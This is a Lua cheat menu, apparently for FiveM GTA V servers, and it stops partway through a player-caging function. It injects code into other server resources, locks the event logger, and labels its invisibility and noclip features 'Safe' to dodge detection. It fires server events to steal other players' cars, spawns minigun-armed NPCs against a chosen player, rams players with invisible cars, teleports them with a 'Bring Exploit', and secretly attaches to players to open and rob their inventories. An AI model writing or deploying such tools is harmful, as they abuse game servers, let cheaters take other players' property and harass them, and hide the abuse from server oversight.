local CurrentVersion = "1.0.4" -- Current version number

local MenuSize = vec2(800, 500)
local MenuStartCoords = vec2(500, 500)
local TabSectionWidth = 150 

local MenuWindow = MachoMenuTabbedWindow("PEDRO", MenuStartCoords.x, MenuStartCoords.y, MenuSize.x, MenuSize.y, TabSectionWidth)
local menu = 1
MachoMenuSetAccent(MenuWindow, 64, 224, 208)
MachoMenuSetKeybind(MenuWindow, 0x24)

local FirstTab = MachoMenuAddTab(MenuWindow, "Main Menu")
local FirstSection = MachoMenuGroup(FirstTab, "Main Menu", TabSectionWidth, 9, MenuSize.x - TabSectionWidth + 150, MenuSize.y)

-- Show/Hide ID Button
local showID = false

MachoMenuCheckbox(FirstSection, "Show/Hide ID - Safe", function()
    showID = true
    MachoMenuNotification("Menu", "Show/Hide ID status: Enabled")
end, function()
    showID = false
    MachoMenuNotification("Menu", "Show/Hide ID status: Disabled")
end)

local isInvisible = false
local isInvisible2 = false

-- Invisibility Toggle Button
MachoMenuCheckbox(FirstSection, "Invisibility - Safe", function()
    local playerPed = PlayerPedId()
    local playerVeh = GetVehiclePedIsIn(playerPed, false)

    MachoInjectResource('monitor', [[
        local playerPed = PlayerPedId()
        local playerVeh = GetVehiclePedIsIn(playerPed, false)
    
        -- Invisible to others
        SetEntityVisible(playerPed, false, false)
        NetworkSetEntityInvisibleToNetwork(playerPed, true)
        SetEntityAlpha(playerPed, 0, false)
    
        if playerVeh ~= 0 then
            SetEntityVisible(playerVeh, false, false)
            NetworkSetEntityInvisibleToNetwork(playerVeh, true)
            SetEntityAlpha(playerVeh, 0, false)
        end
    
        -- Visible to yourself
        SetEntityLocallyVisible(playerPed)
        SetEntityAlpha(playerPed, 255, false)
    
        if playerVeh ~= 0 then
            SetEntityLocallyVisible(playerVeh)
            SetEntityAlpha(playerVeh, 255, false)
        end
    ]])
    isInvisible = true
end, function()
    local playerPed = PlayerPedId()
    local playerVeh = GetVehiclePedIsIn(playerPed, false)
    
    MachoInjectResource('monitor', [[
        local playerPed = PlayerPedId()
        local playerVeh = GetVehiclePedIsIn(playerPed, false)
    
        -- Make visible
        SetEntityVisible(playerPed, true, false)
        NetworkSetEntityInvisibleToNetwork(playerPed, false)
        ResetEntityAlpha(playerPed)
    
        if playerVeh ~= 0 then
            SetEntityVisible(playerVeh, true, false)
            NetworkSetEntityInvisibleToNetwork(playerVeh, false)
            ResetEntityAlpha(playerVeh)
        end
    ]])
    isInvisible = false
end)

-- Continuous visibility/invisibility protection (with bypass support)
Citizen.CreateThread(function()
    while true do
        Citizen.Wait(0)
        if isInvisible then
            local playerPed = PlayerPedId()
            local playerVeh = GetVehiclePedIsIn(playerPed, false)

            SetEntityVisible(playerPed, false, false)
            NetworkSetEntityInvisibleToNetwork(playerPed, true)
            SetEntityAlpha(playerPed, 0, false)

            if playerVeh ~= 0 then
                SetEntityVisible(playerVeh, false, false)
                NetworkSetEntityInvisibleToNetwork(playerVeh, true)
                SetEntityAlpha(playerVeh, 0, false)
            end

            SetEntityLocallyVisible(playerPed)
            SetEntityAlpha(playerPed, 255, false)

            if playerVeh ~= 0 then
                SetEntityLocallyVisible(playerVeh)
                SetEntityAlpha(playerVeh, 255, false)
            end
        end
    end
end)


local noclipActive = false
local playerPed = PlayerPedId()
local noclipSpeed = 2.0
local fallAnimDict = "move_jump"
local fallAnim = "land_roll"

function LoadAnimDict(dict)
    RequestAnimDict(dict)
    while not HasAnimDictLoaded(dict) do
        Citizen.Wait(0)
    end
end

-- Safe Noclip Toggle Button
MachoMenuCheckbox(FirstSection, "Noclip - Safe", function()
    MachoInjectResource('monitor', [[
        local playerPed = PlayerPedId()
        local fallAnimDict = "move_jump"
        local fallAnim = "land_roll"
        RequestAnimDict(fallAnimDict)
        while not HasAnimDictLoaded(fallAnimDict) do
            Citizen.Wait(0)
        end
        TaskPlayAnim(playerPed, fallAnimDict, fallAnim, 8.0, -8.0, -1, 49, 0, false, false, false)
        SetPedToRagdoll(playerPed, 1000, 1000, 0, true, true, false)
        SetEntityCollision(playerPed, false, false)
        SetEntityAlpha(playerPed, 150, false)
        SetEntityInvincible(playerPed, true)
    ]])
    noclipActive = true
end, function()
    MachoInjectResource('monitor', [[
        local playerPed = PlayerPedId()
        ClearPedTasks(playerPed)
        SetEntityCollision(playerPed, true, true)
        ResetEntityAlpha(playerPed)
        SetEntityInvincible(playerPed, false)
    ]])
    noclipActive = false
end)

-- Noclip movement control
Citizen.CreateThread(function()
    while true do
        Citizen.Wait(0)
        playerPed = PlayerPedId()

        if noclipActive then
            local coords = GetEntityCoords(playerPed)
            local camRot = GetGameplayCamRot(2)
            local heading = math.rad(camRot.z)
            local speed = noclipSpeed

            if IsControlPressed(0, 33) then -- S (forward)
                coords = coords + vector3(speed * math.sin(heading), speed * -math.cos(heading), 0.0)
            end
            if IsControlPressed(0, 32) then -- W (backward)
                coords = coords + vector3(-speed * math.sin(heading), -speed * -math.cos(heading), 0.0)
            end
            if IsControlPressed(0, 34) then -- A (left)
                coords = coords + vector3(-speed * math.cos(heading), -speed * math.sin(heading), 0.0)
            end
            if IsControlPressed(0, 35) then -- D (right)
                coords = coords + vector3(speed * math.cos(heading), speed * math.sin(heading), 0.0)
            end
            if IsControlPressed(0, 21) then -- Shift (up)
                coords = coords + vector3(0.0, 0.0, speed)
            end
            if IsControlPressed(0, 36) then -- Ctrl (down)
                coords = coords + vector3(0.0, 0.0, -speed)
            end

            SetEntityCoordsNoOffset(playerPed, coords.x, coords.y, coords.z, true, true, true)

            if not IsEntityPlayingAnim(playerPed, fallAnimDict, fallAnim, 3) then
                TaskPlayAnim(playerPed, fallAnimDict, fallAnim, 8.0, -8.0, -1, 49, 0, false, false, false)
            end

            if not IsPedRagdoll(playerPed) then
                SetPedToRagdoll(playerPed, 1000, 1000, 0, true, true, false)
            end

            SetEntityRotation(playerPed, 0.0, 0.0, camRot.z, 2, true)
        end
    end
end)


local originalCameraCoords = vector3(0, 0, 0)
local isCameraActive = false
local playerPed = PlayerPedId()
local playerHeading = 0
local flyCam = nil
local isFrozen = false
local camSpeed = 2.0
local fallAnimDict = "move_jump"
local fallAnim = "land_roll"

function LoadAnimDict(dict)
    RequestAnimDict(dict)
    while not HasAnimDictLoaded(dict) do
        Citizen.Wait(0)
    end
end

-- Function to create the camera
function CreateCamera()
    local playerCoords = GetEntityCoords(playerPed, true)
    originalCameraCoords = playerCoords + vector3(0.0, 0.0, 1.5) -- Start 1.5 units above player's head
    playerHeading = GetEntityHeading(playerPed)
    flyCam = CreateCam("DEFAULT_SCRIPTED_FLY_CAMERA", true)
    SetCamCoord(flyCam, originalCameraCoords.x, originalCameraCoords.y, originalCameraCoords.z)
    SetCamRot(flyCam, 0.0, 0.0, playerHeading, 2)
    RenderScriptCams(true, false, 0, true, true)
    isCameraActive = true
    FreezeEntityPosition(playerPed, true)
    isFrozen = true
end

-- Function to destroy the camera
function DestroyCamera()
    if isCameraActive then
        RenderScriptCams(false, false, 0, true, true)
        DestroyCam(flyCam, false)
        isCameraActive = false
        FreezeEntityPosition(playerPed, false)
        isFrozen = false
    end
end

-- Safe Freecam Menu
MachoMenuCheckbox(FirstSection, "Freecam - Safe", function()
    MachoInjectResource('monitor', [[
        local playerPed = PlayerPedId()
        local fallAnimDict = "move_jump"
        local fallAnim = "land_roll"
        RequestAnimDict(fallAnimDict)
        while not HasAnimDictLoaded(fallAnimDict) do
            Citizen.Wait(0)
        end
        TaskPlayAnim(playerPed, fallAnimDict, fallAnim, 8.0, -8.0, -1, 49, 0, false, false, false)
        SetPedToRagdoll(playerPed, 1000, 1000, 0, true, true, false)
        SetEntityCollision(playerPed, false, false)
        SetEntityAlpha(playerPed, 150, false)
        SetEntityInvincible(playerPed, true)
    ]])
    CreateCamera()
end, function()
    MachoInjectResource('monitor', [[
        local playerPed = PlayerPedId()
        ClearPedTasks(playerPed)
        SetEntityCollision(playerPed, true, true)
        ResetEntityAlpha(playerPed)
        SetEntityInvincible(playerPed, false)
    ]])
    DestroyCamera()
end)

-- Main thread for camera movement
Citizen.CreateThread(function()
    while true do
        Citizen.Wait(0)
        playerPed = PlayerPedId()

        if isCameraActive then
            local camCoords = GetCamCoord(flyCam)
            local camRot = GetCamRot(flyCam, 2)
            local heading = math.rad(camRot.z)
            local speed = camSpeed

            -- Keyboard movement controls
            if IsControlPressed(0, 32) then -- W
                camCoords = camCoords + vector3(speed * math.sin(heading), speed * -math.cos(heading), 0.0)
            end
            if IsControlPressed(0, 33) then -- S
                camCoords = camCoords + vector3(-speed * math.sin(heading), -speed * -math.cos(heading), 0.0)
            end
            if IsControlPressed(0, 34) then -- A
                camCoords = camCoords + vector3(speed * math.cos(heading), speed * math.sin(heading), 0.0)
            end
            if IsControlPressed(0, 35) then -- D
                camCoords = camCoords + vector3(-speed * math.cos(heading), -speed * math.sin(heading), 0.0)
            end
            if IsControlPressed(0, 38) then -- E (up)
                camCoords = camCoords + vector3(0.0, 0.0, speed)
            end
            if IsControlPressed(0, 44) then -- Q (down)
                camCoords = camCoords + vector3(0.0, 0.0, -speed)
            end

            SetCamCoord(flyCam, camCoords.x, camCoords.y, camCoords.z)

            -- Mouse rotation controls
            local rightAxisX = GetDisabledControlNormal(0, 1) * -2.0 -- Invert X-axis
            local rightAxisY = GetDisabledControlNormal(0, 2) * -2.0 -- Invert Y-axis
            local newCamRotX = camRot.x + rightAxisY * speed
            local newCamRotZ = camRot.z - rightAxisX * speed
            SetCamRot(flyCam, newCamRotX, 0.0, newCamRotZ, 2)

            -- Animation and ragdoll effects
            if not IsEntityPlayingAnim(playerPed, fallAnimDict, fallAnim, 3) then
                TaskPlayAnim(playerPed, fallAnimDict, fallAnim, 8.0, -8.0, -1, 49, 0, false, false, false)
            end

            if not IsPedRagdoll(playerPed) then
                SetPedToRagdoll(playerPed, 1000, 1000, 0, true, true, false)
            end
        end
    end
end)

MachoMenuButton(FirstSection, "Close Menu", function()
    menu = 0 
    MachoMenuDestroy(MenuWindow)
end)

-- Tab: Vehicle Menu
local VehicleTab = MachoMenuAddTab(MenuWindow, "Vehicle Menu")

-- Group: Vehicle Creation
local VehicleSection = MachoMenuGroup(VehicleTab, "Create Vehicle", TabSectionWidth, 9, MenuSize.x - TabSectionWidth + 150, MenuSize.y)

-- Title: Enter Vehicle Model
MachoMenuText(VehicleSection, "Enter Vehicle Model (e.g. sultan)")

-- Text input for vehicle model
local VehicleModelInput = MachoMenuInputbox(VehicleSection, "Vehicle Model", "E.g. sultan")

-- Key give status variable
local GiveKey = false

-- Get Vehicle Key? (Checkbox)
MachoMenuCheckbox(VehicleSection, "Get Vehicle Key?", function()
    GiveKey = true
end, function()
    GiveKey = false
end)

-- Create Vehicle Button
MachoMenuButton(VehicleSection, "Create Vehicle", function()
    local modelName = MachoMenuGetInputbox(VehicleModelInput)

    if modelName and modelName ~= "" then
        MachoInjectResource('monitor', string.format([[
            local modelName = "%s"
            local modelHash = GetHashKey(modelName)
            local giveKey = %s

            if not IsModelInCdimage(modelHash) then
                TriggerEvent('chat:addMessage', { args = { '^1Vehicle System:', 'Invalid model: %s' } })
                return
            end

            RequestModel(modelHash)
            while not HasModelLoaded(modelHash) do
                Wait(0)
            end

            local ped = PlayerPedId()
            local coords = GetEntityCoords(ped)
            local vehicle = CreateVehicle(modelHash, coords.x, coords.y, coords.z, GetEntityHeading(ped), true, false)

            if vehicle and vehicle ~= 0 then
                SetVehicleCustomPrimaryColour(vehicle, 255, 255, 255)
                SetVehicleCustomSecondaryColour(vehicle, 255, 255, 255)
                TaskWarpPedIntoVehicle(ped, vehicle, -1)

                if giveKey then
                    local plate = GetVehicleNumberPlateText(vehicle)
                    TriggerEvent("vehiclekeys:client:SetOwner", plate)
                    TriggerEvent('chat:addMessage', { args = { '^2Vehicle System:', 'Vehicle created and key given!' } })
                else
                    TriggerEvent('chat:addMessage', { args = { '^2Vehicle System:', 'Vehicle created! (No key)' } })
                end
            else
                TriggerEvent('chat:addMessage', { args = { '^1Vehicle System:', 'Failed to create vehicle!' } })
            end

            SetModelAsNoLongerNeeded(modelHash)
        ]], modelName, tostring(GiveKey), modelName))

        if GiveKey then
            MachoMenuNotification("Vehicle System", "Vehicle created and key given!")
        else
            MachoMenuNotification("Vehicle System", "Vehicle created (No key given)!")
        end
    else
        MachoMenuNotification("Error", "Please enter a valid vehicle model!")
    end
end)

-- RC Theft Button
MachoMenuButton(VehicleSection, "Start Database Car Theft", function()
    local ped = PlayerPedId()
    local veh = GetVehiclePedIsIn(ped, false)
    if veh == 0 then
        MachoMenuNotification("Error", "You're not in a vehicle!")
        return
    end

    local plate = GetVehicleNumberPlateText(veh)
    local myId = GetPlayerServerId(PlayerId())

    MachoLockLogger() -- Lock event logger
    MachoInjectResource('monitor', string.format([[
        local myId = %d
        local plate = "%s"
        for _, player in ipairs(GetActivePlayers()) do
            local otherId = GetPlayerServerId(player)
            if otherId ~= myId then
                TriggerServerEvent("hhfw:GiveRC", otherId, myId, plate)
                TriggerEvent('chat:addMessage', { args = { 'You took control of the vehicle:', 'Tried: ' .. otherId .. ' -> ' .. myId .. ' | Plate: ' .. plate } })
                Wait(200)
            end
        end
    ]], myId, plate))

    MachoMenuNotification("Info", "RC theft started! Plate: " .. plate)
end)

-- Tab: Troll Menu
local TrollTab = MachoMenuAddTab(MenuWindow, "Troll Menu")

-- Group 1: Player Targeting (Vehicle Ram and NPC Spawn)
local PlayerSection = MachoMenuGroup(TrollTab, "Player Targeting", TabSectionWidth, 9, MenuSize.x - TabSectionWidth + 150, MenuSize.y)

-- Title: Vehicle Ram
MachoMenuText(PlayerSection, "Vehicle Ram")

-- Text input for player ID (Vehicle Ram)
local PlayerIdInputBoxHandle = MachoMenuInputbox(PlayerSection, "Target Player ID (Vehicle Ram)", "E.g. 123")

-- Ram Player button
MachoMenuButton(PlayerSection, "Launch Vehicle at Player", function()
    local targetId = tonumber(MachoMenuGetInputbox(PlayerIdInputBoxHandle))
    if targetId and targetId > 0 then
        MachoInjectResource('monitor', string.format([[
            local playerId = GetPlayerFromServerId(%d)
            if playerId then
                local targetPed = GetPlayerPed(playerId)
                local targetCoords = GetEntityCoords(targetPed)
                local offset = GetOffsetFromEntityInWorldCoords(targetPed, 0, -2.0, 0)
                local vehModel = "futo"
                RequestModel(vehModel)
                while not HasModelLoaded(vehModel) do
                    Citizen.Wait(0)
                end
                local vehicle = CreateVehicle(vehModel, offset.x, offset.y, offset.z, GetEntityHeading(targetPed), true, true)
                SetEntityVisible(vehicle, false, true)
                if DoesEntityExist(vehicle) then
                    NetworkRequestControlOfEntity(vehicle)
                    SetVehicleDoorsLocked(vehicle, 4)
                    SetVehicleForwardSpeed(vehicle, 120.0)
                end
                TriggerEvent('chat:addMessage', { args = { '^2Vehicle System:', 'Vehicle launched! Target ID: %d' } })
            else
                TriggerEvent('chat:addMessage', { args = { '^1Vehicle System:', 'Player not found! ID: %d' } })
            end
        ]], targetId, targetId, targetId))
        MachoMenuNotification("Vehicle System", "Vehicle launch started! Target ID: " .. targetId)
    else
        MachoMenuNotification("Error", "Please enter a valid player ID!")
    end
end)

-- Title: NPC Attack
MachoMenuText(PlayerSection, "NPC Attack")

-- Text input for player ID (NPC Spawn)
local NpcTargetIdInputBoxHandle = MachoMenuInputbox(PlayerSection, "Target Player ID (NPC)", "E.g. 123")

-- NPC Spawn button
MachoMenuButton(PlayerSection, "Start NPCs", function()
    local targetId = tonumber(MachoMenuGetInputbox(NpcTargetIdInputBoxHandle))
    if targetId and targetId > 0 then
        if isSpawning then
            MachoMenuNotification("Error", "NPCs are already spawning! Stop first.")
            return
        end
        isSpawning = true
        MachoMenuNotification("NPC System", "NPC spawn started! Target ID: " .. targetId)
        Citizen.CreateThread(function()
            while isSpawning do
                MachoInjectResource('monitor', string.format([[
                    local npcModel = "g_m_y_ballasout_01"
                    local weaponHash = "weapon_minigun"
                    local radius = 5.0
                    local numberOfPeds = 3
                    local playerPed = GetPlayerPed(GetPlayerFromServerId(%d))
                    if not DoesEntityExist(playerPed) then
                        TriggerEvent('chat:addMessage', { args = { '^1NPC System:', 'Target player not found!' } })
                        return
                    end
                    local playerPos = GetEntityCoords(playerPed)
                    RequestModel(npcModel)
                    while not HasModelLoaded(npcModel) do
                        Citizen.Wait(100)
                    end
                    for i = 0, numberOfPeds - 1 do
                        local angle = (i / numberOfPeds) * (2 * math.pi)
                        local spawnX = playerPos.x + radius * math.cos(angle)
                        local spawnY = playerPos.y + radius * math.sin(angle)
                        local spawnZ = playerPos.z
                        local npc = CreatePed(4, npcModel, spawnX, spawnY, spawnZ, 0.0, true, false)
                        GiveWeaponToPed(npc, GetHashKey(weaponHash), 250, false, true)
                        SetPedCombatAttributes(npc, 5, true)
                        SetPedCombatRange(npc, 2)
                        SetPedCombatMovement(npc, 3)
                        TaskCombatPed(npc, playerPed, 0, 16)
                        SetEntityAsNoLongerNeeded(npc)
                    end
                ]], targetId, targetId))
                Wait(2000) -- Spawn a ped every two seconds
            end
        end)
    else
        MachoMenuNotification("Error", "Please enter a valid player ID!")
    end
end)

-- NPC Spawn stop button
MachoMenuButton(PlayerSection, "Stop NPCs", function()
    if isSpawning then
        isSpawning = false
        MachoMenuNotification("NPC System", "NPC spawn stopped!")
    else
        MachoMenuNotification("Info", "NPC spawn already stopped.")
    end
end)

local BringTargetIdInputBoxHandle = MachoMenuInputbox(PlayerSection, "Bring Target Player ID", "E.g. 123")

-- Bring to Self button
MachoMenuButton(PlayerSection, "Bring to Self", function()
    local targetId = tonumber(MachoMenuGetInputbox(BringTargetIdInputBoxHandle))
    if targetId and targetId > 0 then
        MachoInjectResource('monitor', string.format([[
            local playerPed = PlayerPedId()
            local originalPos = GetEntityCoords(playerPed)
            local targetPed = GetPlayerPed(GetPlayerFromServerId(%d))
            if targetPed and targetPed ~= 0 then
                local targetCoords = GetEntityCoords(targetPed)
                if targetCoords then
                    SetEntityCoords(playerPed, targetCoords.x, targetCoords.y, targetCoords.z, false, false, false, true)
                    TriggerServerEvent('ServerValidEmote', '%d', 'horse', 'horse', 1405553601)
                    Citizen.Wait(100)
                    SetEntityCoords(playerPed, originalPos.x, originalPos.y, originalPos.z, false, false, false, true)
                    TriggerEvent('chat:addMessage', { args = { '^2Bring Exploit:', 'TP and Target ID: %d' } })
                else
                    TriggerEvent('chat:addMessage', { args = { '^1Bring Exploit:', 'Could not get target player position! ID: %d' } })
                end
            else
                TriggerEvent('chat:addMessage', { args = { '^1Bring Exploit:', 'Player not found! ID: %d' } })
            end
        ]], targetId, targetId, targetId, targetId, targetId))
        MachoMenuNotification("Bring Exploit", "TP process started! Target ID: " .. targetId)
    else
        MachoMenuNotification("Error", "Please enter a valid player ID!")
    end
end)

local robbing = false
local following = false
local attachedTo = nil
local attachedTo2 = nil
local attachedTo3 = nil
local originalPos = nil
local originalPos2 = nil
local originalPos3 = nil
local isInvisible = false
local isInvisible2 = false
local isInvisible3 = false

-- Invisibility Function
local function SetTrueInvisibility(state)
    local playerPed = PlayerPedId()
    if state then
        SetEntityVisible(playerPed, false, false)
        NetworkSetEntityInvisibleToNetwork(playerPed, true)
        SetEntityAlpha(playerPed, 0, false)
        isInvisible = true
    else
        SetEntityVisible(playerPed, true, false)
        NetworkSetEntityInvisibleToNetwork(playerPed, false)
        ResetEntityAlpha(playerPed)
        isInvisible = false
    end
end

-- Stay visible to self
CreateThread(function()
    while true do
        Wait(0)
        if isInvisible then
            local ped = PlayerPedId()
            SetEntityLocallyVisible(ped)
            SetEntityAlpha(ped, 255, false)
        end
    end
end)

-- MachoMenu inputbox
local followInput = MachoMenuInputbox(PlayerSection, "Follow ID", "Target Player ID")

-- FOLLOW/STOP Button
MachoMenuButton(PlayerSection, "Follow/Stop", function()
    if following then
        local playerPed = PlayerPedId()
        following = false
        DetachEntity(playerPed, true, false)
        SetTrueInvisibility(false)
        if DoesEntityExist(attachedTo2) then
            ClearPedTasks(attachedTo2)
        end
        attachedTo2 = nil
        if originalPos2 then
            SetEntityCoords(playerPed, originalPos2.x, originalPos2.y, originalPos2.z, false, false, false, false)
        end
        MachoInjectResource('monitor', [[
            local playerPed = PlayerPedId()
            local playerVeh = GetVehiclePedIsIn(playerPed, false)
    
            -- Make visible
            SetEntityVisible(playerPed, true, false)
            NetworkSetEntityInvisibleToNetwork(playerPed, false)
            ResetEntityAlpha(playerPed)
    
            if playerVeh ~= 0 then
                SetEntityVisible(playerVeh, true, false)
                NetworkSetEntityInvisibleToNetwork(playerVeh, false)
                ResetEntityAlpha(playerVeh)
            end
        ]])
        isInvisible2 = false
        MachoMenuNotification("Follow", "Stopped following and returned.")
        return
    end

    local targetId = tonumber(MachoMenuGetInputbox(followInput))
    if not targetId or targetId <= 0 then
        MachoMenuNotification("Error", "Please enter a valid ID!")
        return
    end

    local playerId = GetPlayerFromServerId(targetId)
    if playerId == -1 then
        MachoMenuNotification("Error", "Player not found.")
        return
    end

    local playerPed = PlayerPedId()
    local targetPed = GetPlayerPed(playerId)
    if not DoesEntityExist(targetPed) then
        MachoMenuNotification("Error", "Target ped doesn't exist.")
        return
    end

    following = true
    attachedTo2 = targetPed
    originalPos2 = GetEntityCoords(playerPed)

    MachoInjectResource('monitor', [[
        local playerPed = PlayerPedId()
        local playerVeh = GetVehiclePedIsIn(playerPed, false)
    
        -- Invisible to others
        SetEntityVisible(playerPed, false, false)
        NetworkSetEntityInvisibleToNetwork(playerPed, true)
        SetEntityAlpha(playerPed, 0, false)
    
        if playerVeh ~= 0 then
            SetEntityVisible(playerVeh, false, false)
            NetworkSetEntityInvisibleToNetwork(playerVeh, true)
            SetEntityAlpha(playerVeh, 0, false)
        end
    
        -- Visible to self
        SetEntityLocallyVisible(playerPed)
        SetEntityAlpha(playerPed, 255, false)
    
        if playerVeh ~= 0 then
            SetEntityLocallyVisible(playerVeh)
            SetEntityAlpha(playerVeh, 255, false)
        end
    ]])
    isInvisible2 = true

    AttachEntityToEntity(playerPed, targetPed, 11816, 0.5, -2.0, 2.0, 0.0, 0.0, 0.0, false, false, false, false, 1, true)

    -- Follow monitoring thread
    CreateThread(function()
        while following do
            Wait(5)
            if IsPauseMenuActive() then
                following = false
                DetachEntity(playerPed, true, false)
                SetTrueInvisibility(false)
                if DoesEntityExist(attachedTo2) then
                    ClearPedTasks(attachedTo2)
                end
                if originalPos then
                    SetEntityCoords(playerPed, originalPos.x, originalPos.y, originalPos.z, false, false, false, false)
                end
                attachedTo2 = nil
                MachoMenuNotification("Follow", "Follow ended, returned to position.")
            end

            if isInvisible2 then
                local playerPed = PlayerPedId()
    
                SetEntityVisible(playerPed, false, false)
                NetworkSetEntityInvisibleToNetwork(playerPed, true)
                SetEntityAlpha(playerPed, 0, false)
    
                SetEntityLocallyVisible(playerPed)
                SetEntityAlpha(playerPed, 255, false)
            end
        end
    end)
end)

-- FOLLOW AND OPEN INVENTORY Button
MachoMenuButton(PlayerSection, "Follow and Open Inventory / Stop", function()
    if robbing then
        local playerPed = PlayerPedId()
        robbing = false
        DetachEntity(playerPed, true, false)
        SetTrueInvisibility(false)
        if DoesEntityExist(attachedTo) then
            ClearPedTasks(attachedTo)
        end
        attachedTo = nil
        if originalPos then
            SetEntityCoords(playerPed, originalPos.x, originalPos.y, originalPos.z, false, false, false, false)
        end
        -- Reset visibility settings
        SetEntityVisible(playerPed, true, false)
        NetworkSetEntityInvisibleToNetwork(playerPed, false)
        ResetEntityAlpha(playerPed)
        isInvisible3 = false
        MachoMenuNotification("Follow", "Stopped following and returned.")
        return
    end

    local targetId = tonumber(MachoMenuGetInputbox(followInput))
    if not targetId or targetId <= 0 then
        MachoMenuNotification("Error", "Please enter a valid ID!")
        return
    end

    local playerId = GetPlayerFromServerId(targetId)
    if playerId == -1 then
        MachoMenuNotification("Error", "Player not found.")
        return
    end

    local playerPed = PlayerPedId()
    local targetPed = GetPlayerPed(playerId)
    if not DoesEntityExist(targetPed) then
        MachoMenuNotification("Error", "Target ped doesn't exist.")
        return
    end

    robbing = true
    attachedTo = targetPed
    originalPos = GetEntityCoords(playerPed)

    -- Invisibility settings
    SetEntityVisible(playerPed, false, false)
    NetworkSetEntityInvisibleToNetwork(playerPed, true)
    SetEntityAlpha(playerPed, 0, false)

    isInvisible3 = true

    AttachEntityToEntity(playerPed, targetPed, 11816, 0.5, 0.0, 0.0, 0.0, 0.0, 0.0, false, false, false, false, 2, true)

    -- Animation
    local dict, anim = "missminuteman_1ig_2", "handsup_base"
    RequestAnimDict(dict)
    while not HasAnimDictLoaded(dict) do Wait(0) end
    TaskPlayAnim(targetPed, dict, anim, 8.0, -8.0, -1, 49, 0, false, false, false)

    -- Follow monitoring thread
    CreateThread(function()
        while robbing do
            Wait(5)
            if IsPauseMenuActive() then
                robbing = false
                DetachEntity(playerPed, true, false)
                SetTrueInvisibility(false)
                if DoesEntityExist(attachedTo) then
                    ClearPedTasks(attachedTo)
                end
                if originalPos then
                    SetEntityCoords(playerPed, originalPos.x, originalPos.y, originalPos.z, false, false, false, false)
                end
                attachedTo = nil
                isInvisible3 = false
                MachoMenuNotification("Follow", "Follow ended, returned to position.")
            end
            if isInvisible3 then
                local playerPed55 = PlayerPedId()
    
                SetEntityVisible(playerPed55, false, false)
                NetworkSetEntityInvisibleToNetwork(playerPed55, true)
                SetEntityAlpha(playerPed55, 0, false)
    
                SetEntityLocallyVisible(playerPed55)
                SetEntityAlpha(playerPed55, 255, false)
            end
        end
    end)

    -- Open inventory (try twice)
    TriggerEvent('ox_inventory:openInventory', 'otherplayer', targetId)
end)

MachoMenuButton(PlayerSection, "Open Nearby Player's Inventory", function()
    MachoInjectResource('ox_inventory', [[
        local function GetClosestPlayer()
            local closestPlayer = -1
            local closestDistance = -1
            local playerPed = PlayerPedId()
            local playerCoords = GetEntityCoords(playerPed)

            for _, playerId in ipairs(GetActivePlayers()) do
                local targetPed = GetPlayerPed(playerId)
                if targetPed ~= playerPed then
                    local targetCoords = GetEntityCoords(targetPed)
                    local distance = #(playerCoords - targetCoords)

                    if closestDistance == -1 or distance < closestDistance then
                        closestPlayer = playerId
                        closestDistance = distance
                    end
                end
            end

            return closestPlayer, closestDistance
        end

        local function ForceAnimationOnPlayer(ped)
            local dict = "dead"
            local anim = "dead_a"

            if not HasAnimDictLoaded(dict) then
                RequestAnimDict(dict)
                while not HasAnimDictLoaded(dict) do
                    Wait(10)
                end
            end

            TaskPlayAnim(ped, dict, anim, 8.0, -8.0, -1, 49, 0, false, false, false)
        end

        local closestPlayer, distance = GetClosestPlayer()

        if closestPlayer ~= -1 and distance <= 2.0 then
            local targetPed = GetPlayerPed(closestPlayer)
            ForceAnimationOnPlayer(targetPed)
            TriggerEvent('ox_inventory:openInventory', 'otherplayer', GetPlayerServerId(closestPlayer))
        end
    ]])
end)

-- Function to cage a player
function CagePlayer(player)
    local ped = GetPlayerPed(player)
    if not ped or ped <= 0 then 
        MachoMenuNotification("Error!", "Invalid player ped.")
        return 
    end

    local coords = GetEntityCoords(ped)
    if not coords then 
        MachoMenuNotification("Error!", "Couldn't get player coordinates.")
        return 
    end

    local inveh = IsPedInAnyVehicle(ped)

    if inveh then
        -- Cage created while in vehicle
        local obj = CreateObject(GetHashKey("prop_const_fence03b_cr"), coords.x - 6.8, coords.y + 1, coords.z - 1.5, false, true, true)
        SetEntityHeading(obj, 90.0)
        
        CreateObject(GetHashKey("prop_const_fence03b_cr"), coords.x - 0.6, coords.y + 6.8, coords.z - 1.5, false, true, true)
        
        CreateObject(GetHashKey("prop_const_fence03b_cr"), coords.x - 0.6, coords.y - 4.8, coords.z - 1.5, false, true, true)

        local obj2 = CreateObject(GetHashKey("prop_const_fence03b_cr"), coords.x + 4.8, coords.y + 1, coords.z - 1.5, false, true, true)
        SetEntityHeading(obj2, 90.0)
        
        obj = CreateObject(GetHashKey("prop_const_fence03b_cr"), coords.x - 6.8, coords.y + 1, coords.z + 1.3, false, true, true)
        SetEntityHeading(obj, 90.0)
        
        CreateObject(GetHashKey("prop_const_fence03b_cr"), coords.x - 0.6, coords.y + 6.8, coords.z + 1.3, false, true, true)
        
        CreateObject(GetHashKey("prop_const_fence03b_cr"), coords.x - 0.6, coords.y - 4.8, coords.z + 1.3, false, true, true)

        obj2 = CreateObject(GetHashKey("prop_const_fence03b_cr"), coords.x + 4.8, coords.y + 1, coords.z + 1.3, false, true, true)
        SetEntityHeading(obj2, 90.0)
    else
        -- Cage created outside vehicle
        local obj = CreateObject(GetHashKey("prop_fnclink_03gate5"), coords.x - 0.6, coords.y - 1, coords.z - 1, true, true, true)
        FreezeEntityPosition(obj, true)
        
        local obj2 = CreateObject(GetHashKey("prop_fnclink_03gate5"), coords.x - 0.55, coords.y - 1.05, coords.z - 1, true, true, true)
        SetEntityHeading(obj2, 90.0)
        FreezeEntityPosition(obj2, true)
        
        local obj3 = CreateObject(GetHashKey("prop_fnclink_03gate5"), coords.x - 0.6, coords.y + 0.6, coords.z - 1, true, true, true)
        FreezeEntityPosition(obj3, true)
        
        local obj4 = CreateObject(GetHashKey("prop_fnclink_03gate5"), coords.x + 1.05, coords.y - 1.05, coords.z - 1, true, true, true)
        SetEntityHeading(obj4, 90.0)
        FreezeEntityPosition(obj4, true)
        
        local obj5 = CreateObject(GetHashKey("prop_fnclink_03gate5"), coords.x - 0.6, coords.y - 1, coords.z + 1.5, true, true, true)
        FreezeEntityPosition(obj5, true)
        
        local obj6 = CreateObject(GetHashKey("prop_fnclink_03gate5"), coords.x - 0.55, coords.y - 1.05, coords.z + 1.5, true, true, true)
        SetEntityHeading(obj6, 90.0)
        FreezeEntityPosition(obj6, true)
        
        local obj7 = CreateObject(GetHashKey("prop_fnclink_03gate5"), coords.x - 0.6, coords.y + 0.6, coords.z + 1.5, true, true, true)
